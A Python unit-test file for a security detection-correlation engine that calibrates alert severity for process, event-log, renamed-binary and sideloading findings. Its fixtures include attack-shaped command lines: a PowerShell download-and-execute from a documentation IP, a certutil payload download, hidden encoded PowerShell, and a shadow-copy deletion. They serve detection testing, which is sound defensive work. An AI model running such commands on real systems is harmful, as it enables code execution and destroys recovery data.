"""Severity inflation (rules audit batch 3): a name, a keyword or a count is not evidence.

Each item has a benign shape that must stop over-claiming and an attack shape that must
still be found:

  D1-D3  DetectRaptor Evtx rows: an ATT&CK id in the rule NAME is medium, the row carries
         its content (so content rules and the catalogue read it), and its own record key
         keeps two different events apart.
  D4     a technique from a rule name or a tool word only on a high row.
  D5     the same detection about the same object on most hosts on several days: medium.
  B1-B5  bursts: severity from what is inside, bounded span, the same burst on many
         hosts is one row, an undated segment does not crash.
  P10    "Suspicious process": what the process runs, not keywords over its row.
  P11-13 spawn chains: exact names, time order, a browser's native helper is low.
  P27/29 renamed / known-tool copies: high only when it ran or hides in a writable folder.
  P18    DLL sideloading needs the program beside the DLL.
  P22    an archive is corroborated only by a real detection BEFORE it.
  P21b   a revoked boot loader is medium.

Synthetic hosts, users and paths only.
"""
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import C as correlate, lib  # noqa: E402
from services.fusion import render  # noqa: E402
from services.fusion.mappers import map_agentic  # noqa: E402
from services.fusion.schema import Entity, Finding, FusionGraph  # noqa: E402

HAY = "Windows.Hayabusa.Rules"
EVTX = "DetectRaptor.Windows.Detection.Evtx"
REN = "DetectRaptor.Windows.Detection.BinaryRename"
PSL = "Windows.System.Pslist"
WIN = {"start": "2016-01-01T00:00:00Z", "end": None}


def host(i):
    return {"_hostname": f"WS{i:02d}", "_client_id": f"C.{i}"}


def fuse(data, floor="medium", window=None, baseline=None):
    ents, rels = map_agentic(data, run_id="r1")
    return correlate.assemble("c", [(ents, rels)], ["r1"], min_severity=floor, window=window, baseline=baseline)


def titled(g, text):
    return [f for f in g.findings if text in f.title]


def evtx(rule, ts, cmd, h=1, crit=None, eid=4688):
    return {"EventTime": ts, "Computer": f"WS{h:02d}", "Channel": "Security", "EventID": eid,
            "Detection": {"Name": rule, **({"Criticality": crit} if crit else {})},
            "EventData": {"NewProcessName": cmd.split(" ")[0], "CommandLine": cmd},
            "Message": "A new process has been created.", **host(h)}


B64_CMD = "y.exe -enc ZQBjAGgAbwAgAGgAaQA="          # "echo hi", UTF-16LE


def hay(title, ts, details, h=1, level="high", rec=1, eid=1):
    return {"Title": title, "Level": level, "Channel": "Microsoft-Windows-Sysmon/Operational", "EID": eid,
            "Computer": f"WS{h:02d}", "Timestamp": ts, "RecordID": rec, "Details": details, **host(h)}


class EvtxRows(unittest.TestCase):                                         # D1, D2, D3
    def test_an_attack_id_in_the_rule_name_is_medium_and_carries_its_content(self):
        ents, _ = map_agentic({EVTX: [evtx("T1567.002-Use of 32-bit LOLBINs", "2026-03-01T10:00:00Z",
                                           r"C:\Windows\SysWOW64\expand.exe a.cab b")]}, run_id="r1")
        (e,) = [e for e in ents if e.type == "event"]
        self.assertEqual("medium", e.severity)
        self.assertEqual({"detection", "sigma"}, set(e.flags))
        self.assertIn("expand.exe", e.attrs["ev_cmdline"])
        self.assertEqual("T1567.002-Use of 32-bit LOLBINs", e.attrs["title"])
        g = fuse({EVTX: [evtx("T1567.002-Use of 32-bit LOLBINs", "2026-03-01T10:00:00Z",
                              r"C:\Windows\SysWOW64\expand.exe a.cab b")]})
        (f,) = g.findings
        self.assertEqual("medium", f.severity)
        self.assertEqual([], f.mitre)                       # D4: no Exfiltration from a name
        self.assertNotEqual("Exfiltration", render._phase(f))

    def test_unfinished_rules_are_not_findings_and_a_high_criticality_is_kept(self):
        g = fuse({EVTX: [evtx("Powershell Suspicious CommandLet - IN DEVELOPMENT", "2026-03-01T10:00:00Z",
                              "powershell.exe -c Get-Process"),
                         evtx("Credential Tool", "2026-03-01T11:00:00Z", "tool.exe -x", crit="High")]})
        self.assertEqual(["high"], [f.severity for f in g.findings])

    def test_a_destructive_command_is_still_high(self):
        g = fuse({EVTX: [evtx("T1490-Delete Volume Shadow Copies", "2026-03-01T10:00:00Z",
                              r"C:\Windows\System32\vssadmin.exe delete shadows /all /quiet")]})
        hit = titled(g, "Recovery-inhibiting command")
        self.assertEqual(["high"], [f.severity for f in hit], [f.title for f in g.findings])
        self.assertIn("T1490", hit[0].mitre)

    def test_two_events_a_minute_apart_are_not_one_event(self):
        g = fuse({EVTX: [evtx("Rule A", "2026-03-01T10:00:00Z", r"C:\Windows\SysWOW64\expand.exe x", crit="High"),
                         evtx("Rule B", "2026-03-01T10:00:50Z", r"C:\Windows\System32\vssadmin.exe list", crit="High")]})
        self.assertEqual(2, len(g.findings), [f.title for f in g.findings])
        # two rules on ONE record still fold
        g = fuse({EVTX: [evtx("Rule A", "2026-03-01T10:00:00Z", r"C:\x\a.exe y", crit="High"),
                         evtx("Rule B", "2026-03-01T10:00:00Z", r"C:\x\a.exe y", crit="High")]})
        self.assertEqual(1, len(g.findings), [f.title for f in g.findings])
        self.assertIn("(+1 related)", g.findings[0].title)


class TechniquesFromWords(unittest.TestCase):                              # D4
    def test_a_tool_name_is_not_a_technique(self):
        self.assertNotIn("T1003.001", correlate._techniques_for_title("Mimikatz Execution via PowerShell"))
        self.assertIn("T1003.001", correlate._techniques_for_title("Credential Dumping Tools Accessing LSASS Memory"))

    def test_only_a_high_row_takes_ids_from_its_own_words(self):
        g = FusionGraph(case_id="c")
        g.add_finding(Finding(id="a", title="SIGMA: T1490-Delete Volume Shadow Copies on WS01",
                              severity="medium", confidence="medium", summary="", kind="single"))
        g.add_finding(Finding(id="b", title="SIGMA: T1059.001-Use of Base64 Commands on WS01",
                              severity="high", confidence="medium", summary="", kind="single"))
        correlate._recover_mitre_from_text(g)
        correlate._mitre_from_rule_titles(g)
        self.assertEqual(([], ["T1059.001"]), (g.findings[0].mitre, g.findings[1].mitre))


class FleetRoutine(unittest.TestCase):                                     # D5
    CMD = r"powershell.exe -ExecutionPolicy Bypass -File C:\Windows\Temp\{n}.ps1"

    def _rows(self, hosts, days, cmd=CMD):
        return [hay("Script Interpreter Execution From Suspicious Folder", f"2026-03-{d:02d}T02:00:00Z",
                    f"Cmdline: {cmd.format(n=f'{h}{d}a1b2c3d4')} ¦ Proc: C:\\Windows\\System32\\powershell.exe",
                    h=h, rec=h * 10 + d) for h in hosts for d in days]

    def _sev(self, g):
        return sorted(f.severity for f in titled(g, "Script Interpreter"))

    def test_the_same_command_on_most_hosts_on_several_days_is_medium(self):
        g = fuse({HAY: self._rows(range(1, 13), (1, 2, 3, 4))})
        rows = titled(g, "Script Interpreter")
        self.assertEqual(["medium"] * 12, self._sev(g))
        self.assertIn("Routine across 12 of 12 hosts on 4 days", rows[0].summary)
        self.assertEqual("fleet-routine", rows[0].lowered_by["rule"])

    def test_half_the_hosts_for_weeks_is_routine_too(self):
        # 6 of 12 hosts is not "most", but every day for 15 days is a routine
        other = [hay("Other", "2026-03-01T01:00:00Z", "Cmdline: x.exe", h=h, rec=5000 + h) for h in range(7, 13)]
        self.assertEqual({"medium"}, set(self._sev(fuse({HAY: self._rows(range(1, 7), range(1, 16)) + other}))))
        self.assertEqual({"high"}, set(self._sev(fuse({HAY: self._rows(range(1, 7), range(1, 5)) + other}))))

    def test_a_one_day_push_and_a_different_command_stay_high(self):
        self.assertEqual(["high"] * 12, self._sev(fuse({HAY: self._rows(range(1, 13), (1,))})))
        rows = self._rows(range(1, 13), (1, 2, 3, 4)) + [
            hay("Script Interpreter Execution From Suspicious Folder", "2026-03-05T02:00:00Z",
                "Cmdline: powershell.exe -c iwr http://203.0.113.9/x | iex ¦ Proc: powershell.exe", h=13, rec=999)]
        g = fuse({HAY: rows})
        odd = [f for f in titled(g, "Script Interpreter") if "WS13" in f.title]
        self.assertEqual(["high"], [f.severity for f in odd])


class Bursts(unittest.TestCase):                                           # B1-B5
    TITLES = ("Suspicious PowerShell Invocation", "Security Eventlog Cleared", "LSASS Memory Access")

    def _rows(self, h=1, day="2026-03-01", start=10, step_min=1, level="medium"):
        return [hay(t, f"{day}T{start + (i * step_min) // 60:02d}:{(i * step_min) % 60:02d}:00Z",
                    f"Cmdline: x{i}.exe", h=h, level=level, rec=h * 100 + i)
                for i, t in enumerate(self.TITLES)]

    def _bursts(self, rows):
        return [f for f in fuse({HAY: rows}, window=WIN).findings if f.title.startswith("Burst of")]

    def test_a_burst_of_mediums_is_medium(self):
        (b,) = self._bursts(self._rows())
        self.assertEqual(("medium", "medium"), (b.severity, b.confidence))
        self.assertNotIn("not isolated noise", b.summary)

    def test_a_burst_never_chains_for_hours(self):
        self.assertEqual([], self._bursts(self._rows(step_min=130)))     # 4:20 h: two segments, too few each

    def test_the_same_burst_on_many_hosts_is_one_row(self):
        rows = [r for h in range(1, 7) for r in self._rows(h=h)]
        (b,) = self._bursts(rows)
        self.assertIn("on 6 hosts", b.title)
        self.assertEqual(6, len(b.parts))
        self.assertEqual(6, len(b.asset_ids))

    def test_the_baseline_takes_a_detection_out_only_for_the_same_object(self):   # batch 6 item 1
        rows = self._rows()
        clean = [hay(self.TITLES[0], "2026-02-01T10:00:00Z", "Cmdline: other-object.exe -q", rec=9)]
        base = correlate.baseline_fingerprint(fuse({HAY: clean}, window=WIN))
        bursts = [f for f in fuse({HAY: rows}, window=WIN, baseline=base).findings if f.title.startswith("Burst of")]
        self.assertEqual(["Burst of 3"], [b.title[:10] for b in bursts])
        same = [hay(self.TITLES[0], "2026-02-01T10:00:00Z", "Cmdline: x0.exe", rec=9)]
        base = correlate.baseline_fingerprint(fuse({HAY: same}, window=WIN))
        g = fuse({HAY: rows}, window=WIN, baseline=base)
        self.assertFalse([f for f in g.findings if f.title.startswith("Burst of")])
        (f,) = [f for f in g.findings if self.TITLES[0] in f.title]     # its own row, lowered, kept
        self.assertEqual(("low", "baseline"), (f.severity, f.lowered_by["rule"]))

    def test_a_straggler_does_not_dilute_a_tight_high_core(self):          # batch 6 item 1
        rows = self._rows()
        rows[1]["Level"] = "high"                         # its own row, inside the span
        # The command holds base64, as the rule's name says (claim-base64-not-in-command
        # lowers a row whose command does not).
        late = hay("Base64 Encoded Command", "2026-03-01T11:27:00Z", f"Cmdline: {B64_CMD}", rec=150, level="medium")
        (b,) = self._bursts(rows + [late])
        self.assertIn("Burst of 3 detections in 87 min", b.title)
        self.assertEqual("high", b.severity)
        # no high detection at all: medium, however tight
        late = hay("Base64 Encoded Command", "2026-03-01T10:02:00Z", f"Cmdline: {B64_CMD}", rec=150, level="medium")
        (b,) = self._bursts(self._rows() + [late])
        self.assertEqual("medium", b.severity)

    def test_an_undated_segment_does_not_lose_every_burst(self):
        g = FusionGraph(case_id="c")
        g.upsert(Entity(id="asset:endpoint:C.1", type="asset", label="WS01", attrs={"_assets": []}))
        for i, t in enumerate(self.TITLES):
            g.upsert(Entity(id=f"ev{i}", type="event", label=t, severity="medium", flags=["sigma"],
                            attrs={"title": t, "_assets": ["asset:endpoint:C.1"]}))
        correlate._coordinated_activity(g, window=WIN)
        (b,) = g.findings
        self.assertIn("undated", b.summary)


def process_score(name, exe, cmd):
    return lib._process_score(name, exe or "", cmd, lambda args: lib._rule_text(args)[1][0])


class ProcessScore(unittest.TestCase):                                     # P10
    def test_names_and_paths_in_arguments_do_not_count(self):
        for name, exe, cmd in (
                ("SearchProtocolHost.exe", r"C:\Windows\System32\SearchProtocolHost.exe",
                 r'"C:\Windows\system32\SearchProtocolHost.exe" Global\X "C:\ProgramData\Microsoft\Search\Data\Temp\usgthrsvc"'),
                ("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 r"powershell.exe -ExecutionPolicy Bypass -File C:\ProgramData\agent\automation_1.ps1"),
                ("schtasks.exe", r"C:\Windows\System32\schtasks.exe",
                 r'schtasks.exe /create /tn x /tr "C:\Program Files\WindowsPowerShell\Modules\a.ps1"')):
            self.assertLess(process_score(name, exe, cmd), 20, name)

    def test_what_attackers_run_is_still_high(self):
        self.assertGreaterEqual(process_score("powershell.exe", None, "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AA=="), 20)
        self.assertGreaterEqual(process_score("certutil.exe", None, "certutil -urlcache -f http://203.0.113.5/a a.exe"), 20)


def proc(pid, ppid, name, exe, ct, cmd=None, h=1, **extra):
    return {"Pid": pid, "Ppid": ppid, "Name": name, "Exe": exe, "CommandLine": cmd or exe,
            "CreateTime": ct, **host(h), **extra}


class SpawnChains(unittest.TestCase):                                      # P11-P13
    def _chain(self, parent, child, cmd=None, pct="2026-03-01T08:00:00Z", cct="2026-03-01T08:01:00Z",
               pdir="C:\\Apps"):
        g = fuse({PSL: [proc(10, 4, parent, f"{pdir}\\{parent}", pct),
                        proc(20, 10, child, f"C:\\Windows\\System32\\{child}", cct, cmd)]})
        return [f for f in g.findings if f.id.startswith(correlate._fid("chain", "")[:0]) and "→" in f.title
                or "native helper" in f.title]

    def test_office_and_browser_starting_a_script_host_stays_high(self):
        (f,) = self._chain("WINWORD.EXE", "powershell.exe", "powershell -enc AAAA")
        self.assertEqual("high", f.severity)
        self.assertNotIn("phishing", f.title)
        (f,) = self._chain("msedge.exe", "mshta.exe")
        self.assertEqual("high", f.severity)

    def test_webview_a_younger_parent_and_a_native_helper_do_not_over_claim(self):
        self.assertEqual([], self._chain("msedgewebview2.exe", "powershell.exe"))
        self.assertEqual([], self._chain("EXCEL.EXE", "cmd.exe", pct="2026-03-01T12:00:00Z"))
        helper = (r'C:\WINDOWS\system32\cmd.exe /d /s /c ""C:\Program Files\Vendor\host.exe" '
                  r'chrome-extension://abcdefghijklmnopabcdefghijklmnop/" < \\.\pipe\chrome.nativeMessaging.in.0a1b '
                  r'> \\.\pipe\chrome.nativeMessaging.out.0a1b')
        (f,) = self._chain("chrome.exe", "cmd.exe", helper, pdir="C:\\Program Files\\Google\\Chrome\\Application")
        self.assertEqual("low", f.severity)
        self.assertIn("host.exe", f.title)
        self.assertEqual([], f.mitre)
        # review round 5: a browser NAMED so in a user folder, or a helper in one, is the chain
        (f,) = self._chain("chrome.exe", "cmd.exe", helper, pdir="C:\\Users\\Public")
        self.assertEqual("high", f.severity)
        (f,) = self._chain("chrome.exe", "cmd.exe", helper.replace("Program Files\\Vendor", "Users\\Public\\upd"),
                           pdir="C:\\Program Files\\Google\\Chrome\\Application")
        self.assertEqual("high", f.severity)


def renamed(name, orig, path, sha, h=1, btime="2026-03-01T10:00:00Z"):
    return {"Name": name, "OSPath": path, "Hash": {"SHA256": sha},
            "VersionInformation": {"OriginalFilename": orig}, "Btime": btime, **host(h)}


class FileCopies(unittest.TestCase):                                       # P27, P29, D9
    def _rows(self, data):
        g = fuse(data, floor="low")
        return {f.title.rsplit(" on ", 1)[0]: f for f in g.findings
                if f.title.startswith(("Renamed binary", "Known tool", "Same file", "Same unsigned"))}

    def test_a_copy_that_never_ran_is_not_high(self):
        fs = self._rows({REN: [renamed("svc.exe", "Cmd.Exe", r"C:\Program Files\Vendor\Patch\svc.exe", "a" * 64),
                               renamed("procdump64.exe", "procdump", r"C:\Tools\procdump64.exe", "b" * 64),
                               renamed("0123456789abcdef0123456789abcdef01234567.exe", "certutil.exe",
                                       r"C:\ProgramData\Vendor\Store\0123456789abcdef0123456789abcdef01234567.exe",
                                       "c" * 64)]})
        self.assertEqual("medium", fs["Renamed binary: Cmd.Exe copied as svc.exe"].severity)
        self.assertEqual("medium", fs["Renamed binary: procdump copied as procdump64.exe"].severity)
        hexed = next(f for t, f in fs.items() if "0123456789" in t)
        self.assertEqual(("low", "content-addressed-store"), (hexed.severity, hexed.lowered_by["rule"]))

    def test_a_copy_that_ran_or_hides_in_a_user_folder_stays_high(self):
        fs = self._rows({REN: [renamed("svchost.exe", "Cmd.Exe", r"C:\Users\Public\x\svchost.exe", "d" * 64),
                               renamed("upd.exe", "PowerShell.EXE", r"C:\Tools\upd.exe", "e" * 64)],
                         HAY: [hay("Renamed PowerShell", "2026-03-01T10:05:00Z",
                                   r"Cmdline: C:\Tools\upd.exe -nop ¦ Proc: C:\Tools\upd.exe")]})
        self.assertEqual("high", fs["Renamed binary: Cmd.Exe copied as svchost.exe"].severity)
        ran = fs["Renamed binary: PowerShell.EXE copied as upd.exe"]
        self.assertEqual("high", ran.severity)
        self.assertIn("show it ran", ran.summary)

    def test_one_file_on_many_hosts_is_counted_once(self):
        data = {REN: [renamed("7za.exe", "7z.exe", r"C:\ProgramData\Agent\Patch\7za.exe", "f" * 64, h=i,
                              btime=f"2026-03-{1 + i % 5:02d}T10:00:00Z") for i in range(1, 13)]}
        fs = self._rows(data)
        rows = [f for t, f in fs.items() if t.startswith("Renamed binary")]
        self.assertEqual({"low"}, {f.severity for f in rows})
        self.assertEqual("fleet-routine", rows[0].lowered_by["rule"])
        (same,) = [f for t, f in fs.items() if t.startswith("Same file")]
        self.assertEqual(("low", []), (same.severity, same.mitre))

    def test_a_hex_or_guid_name_in_a_writable_folder_is_a_disguise(self):    # batch 6 item 12
        for path in (r"C:\Users\Public\3f2a9c1d4e5b6a7f8091a2b3c4d5e6f7.exe",
                     r"C:\ProgramData\{0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0}.exe"):
            fs = self._rows({REN: [renamed(path.rsplit("\\", 1)[1], "mimikatz.exe", path, "c" * 64)]})
            (f,) = [f for t, f in fs.items() if t.startswith("Renamed binary")]
            self.assertEqual("high", f.severity, path)
        # its own hash as its name is a content-addressed copy, wherever it sits
        path = "C:\\Users\\Public\\store\\" + "c" * 64 + ".exe"
        fs = self._rows({REN: [renamed("c" * 64 + ".exe", "certutil.exe", path, "c" * 64)]})
        (f,) = [f for t, f in fs.items() if t.startswith("Renamed binary")]
        self.assertEqual(("low", "content-addressed-store"), (f.severity, f.lowered_by["rule"]))

    def test_a_versioned_tool_shown_running_gets_its_rating_back(self):     # batch 6 item 9
        path = r"C:\Users\bob\AppData\Local\Temp\mimikatz_2.2.0.exe"
        ren = renamed("mimikatz_2.2.0.exe", "mimikatz.exe", path, "ab" * 32)
        fs = self._rows({REN: [ren]})
        self.assertEqual("medium", fs["Renamed binary: mimikatz.exe copied as mimikatz_2.2.0.exe"].severity)
        fs = self._rows({REN: [ren], PSL: [proc(600, 4, "mimikatz_2.2.0.exe", path, "2026-03-01T10:01:00Z")]})
        f = fs["Renamed binary: mimikatz.exe copied as mimikatz_2.2.0.exe"]
        self.assertEqual("high", f.severity)
        self.assertIn("not the installer", f.summary)
        # an installer that ran is what an installer does: it keeps the lowered rating
        path = r"C:\Users\bob\Downloads\putty-64bit-0.81-installer.exe"
        fs = self._rows({REN: [renamed("putty-64bit-0.81-installer.exe", "PuTTY.exe", path, "cd" * 32)],
                         PSL: [proc(601, 4, "putty-64bit-0.81-installer.exe", path, "2026-03-01T10:01:00Z")]})
        self.assertEqual("medium", fs["Renamed binary: PuTTY.exe copied as putty-64bit-0.81-installer.exe"].severity)

    def test_an_unsigned_tool_running_on_hosts_within_a_day_is_a_transfer(self):
        un = {"Authenticode": {"Trusted": "untrusted"}, "Hash": {"SHA256": "9" * 64}}
        fs = self._rows({PSL: [proc(30, 4, "t.exe", r"C:\Users\Public\t.exe", f"2026-03-01T1{i}:00:00Z", h=i, **un)
                               for i in (1, 2, 3)]})
        (f,) = [f for t, f in fs.items() if t.startswith("Same unsigned binary")]
        self.assertEqual(("high", ["T1570"]), (f.severity, f.mitre))


HJ = "DetectRaptor.Windows.Detection.HijackLibsMFT"


def hijack(path, folder, h=1):
    return {"HijackLibInfo": {"DllName": "libx.dll", "Type": "Sideloading",
                              "ExpectedLocation": r"\\Program Files( \(x86\))?\\Vendor\\app",
                              "ExecutablePath": r"\\Program Files( \(x86\))?\\Vendor\\app\\App\.exe"},
            "OSPath": path, "Folder": folder, "FNTimestamps": {"Created0x30": "2026-03-01T10:00:00Z"}, **host(h)}


class Sideloading(unittest.TestCase):                                      # P18-P20
    def _rows(self, *rows):
        return [f for f in fuse({HJ: list(rows)}, floor="low").findings if "DLL" in f.title]

    def test_the_pair_outside_its_home_is_a_sideload(self):
        (f,) = self._rows(hijack(r"C:\Kits\bin\libx.dll", [r"C:\Kits\bin\App.exe", r"C:\Kits\bin\libx.dll"]))
        self.assertTrue(f.title.startswith("DLL sideloading pair — libx.dll beside app.exe"), f.title)
        self.assertEqual("medium", f.severity)
        (f,) = self._rows(hijack(r"C:\Users\a\AppData\Local\x\libx.dll", [r"C:\Users\a\AppData\Local\x\App.exe"]))
        self.assertEqual("high", f.severity)

    def test_a_lone_dll_in_a_vendor_folder_or_its_home_is_low(self):
        (f,) = self._rows(hijack(r"C:\Program Files\Other\libx.dll", [r"C:\Program Files\Other\libx.dll"]))
        self.assertEqual(("low", "Sideload-prone DLL outside its usual folder"), (f.severity, f.title.split(" — ")[0]))
        (f,) = self._rows(hijack(r"C:\Program Files\Vendor\app\libx.dll", [r"C:\Program Files\Vendor\app\App.exe"]))
        self.assertEqual("low", f.severity)

    def test_two_copies_are_two_rows(self):
        self.assertEqual(2, len(self._rows(hijack(r"C:\Kits\libx.dll", []), hijack(r"C:\Program Files\B\libx.dll", []))))


class StagingArchive(unittest.TestCase):                                   # P22
    def _g(self, det_ts):
        g = FusionGraph(case_id="c")
        g.upsert(Entity(id="h1", type="asset", label="H1", attrs={"_assets": ["h1"]}))
        g.upsert(Entity(id="ev1", type="event", label="MFT", flags=["mft_detection"], severity="high",
                        attrs={"path": r"C:\ProgramData\Agent\logs\logs.zip", "_assets": ["h1"]},
                        first_seen="2026-03-01T10:00:00Z"))
        g.add_finding(Finding(id="f1", title="SIGMA: Something on H1", severity="high", confidence="medium",
                              summary="", asset_ids=["h1"], ts=det_ts, kind="single"))
        correlate._staging_archive_findings(g)
        return [f for f in g.findings if "T1560.001" in (f.mitre or [])]

    def test_only_a_detection_before_the_archive_corroborates_it(self):
        self.assertEqual([], self._g("2026-03-01T10:50:00Z"))
        (f,) = self._g("2026-03-01T09:30:00Z")
        self.assertEqual("medium", f.severity)


class Bootloader(unittest.TestCase):                                       # P21b
    def test_a_revoked_boot_loader_is_medium_with_a_factual_title(self):
        row = {"Detection": {"Name": "bootmgfw.efi", "Category": "Revoked Bootloaders"},
               "OSPath": r"\EFI\Microsoft\Boot\bootmgfw.efi", **host(1)}
        (f,) = fuse({"DetectRaptor.Windows.Detection.Bootloaders": [row]}).findings
        self.assertEqual("medium", f.severity)
        self.assertTrue(f.title.startswith("Revoked boot loader on the EFI partition — bootmgfw.efi"), f.title)
        self.assertEqual(["T1542.003"], f.mitre)


if __name__ == "__main__":
    unittest.main()
